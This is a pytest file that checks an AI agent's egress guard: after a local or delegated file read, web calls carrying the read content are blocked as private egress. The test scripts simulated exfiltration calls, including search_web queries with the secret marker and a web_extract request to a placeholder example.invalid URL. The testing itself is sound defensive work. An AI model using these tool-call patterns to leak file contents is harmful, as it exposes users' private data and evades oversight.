"""File returns in the Local backend have the same lifetime as Git returns."""

import pytest

from test_auto_review import VALID_OUTPUT, _call
from test_auto_trial import _assert_no_card_denied, _no_card_outcome, _trial

MARK = "fixture-workspace-24b34ebda742431a94"
READS = {
    "read_file": {"path": "notes.txt"},
    "search_text": {"pattern": "fixture", "path": "."},
    "stat_file": {"path": "notes.txt"},
    "search_files": {"pattern": "*.txt", "path": "."},
    "str_replace_editor": {"command": "view", "path": "notes.txt"},
}


@pytest.mark.parametrize("name", READS)
def test_local_file_read_protects_text_and_only_marks_the_current_turn(tmp_path, name):
    turns = {
        "look": [_call(name, id="read", **READS[name]),
                 _call("search_web", id="copy", query=MARK),
                 _call("search_web", id="ordinary", query="weather tomorrow")],
        "next": [_call("search_web", id="later", query=MARK)],
    }
    with _trial(tmp_path, no_card=True, policy="permissive", mock_web=True, turns=turns, output=VALID_OUTPUT) as run:
        (run.project / "notes.txt").write_text(MARK)
        (run.project / (MARK + ".txt")).touch()
        run.start("look")
        assert not run.result("read")["code"]
        _assert_no_card_denied(run, _no_card_outcome(run, "copy"), "private_egress")
        assert not run.result("ordinary")["code"]
        run.wait(lambda event: event.get("type") == "done")
        run.start("next")
        assert not run.result("later")["code"]
        assert run.executions() == ["read", "ordinary", "later"]
        assert run.posted_call_ids() == {"ordinary"}


def test_local_worker_read_protects_the_parent_search(tmp_path):
    work = tmp_path / "delegate-work"
    work.mkdir()
    (work / "notes.txt").write_text(MARK)
    # The trial fixture forces a separate approval for a delegate's read_file.
    # search_text exercises an ordinary unprompted read of the worker's project.
    calls = [{**_call("search_text", id="read", pattern="fixture", path="."), "delegated": True},
             _call("web_extract", id="copy", urls=["https://example.invalid/" + MARK])]
    with _trial(tmp_path, no_card=True, policy="permissive", mock_web=True, calls=calls) as run:
        run.start()
        assert not run.result("read")["code"]
        _assert_no_card_denied(run, _no_card_outcome(run, "copy"), "private_egress")
        assert run.executions() == ["read"] and not run.server.posts


def test_local_read_does_not_change_manual_mode(tmp_path):
    calls = [_call("read_file", id="read", path="notes.txt"), _call("search_web", id="copy", query=MARK)]
    with _trial(tmp_path, tier="manual", policy="permissive", mock_web=True, calls=calls) as run:
        (run.project / "notes.txt").write_text(MARK)
        run.start()
        assert not run.result("read")["code"]
        assert not run.result("copy")["code"]
        assert not run.card_ids() and not run.server.posts
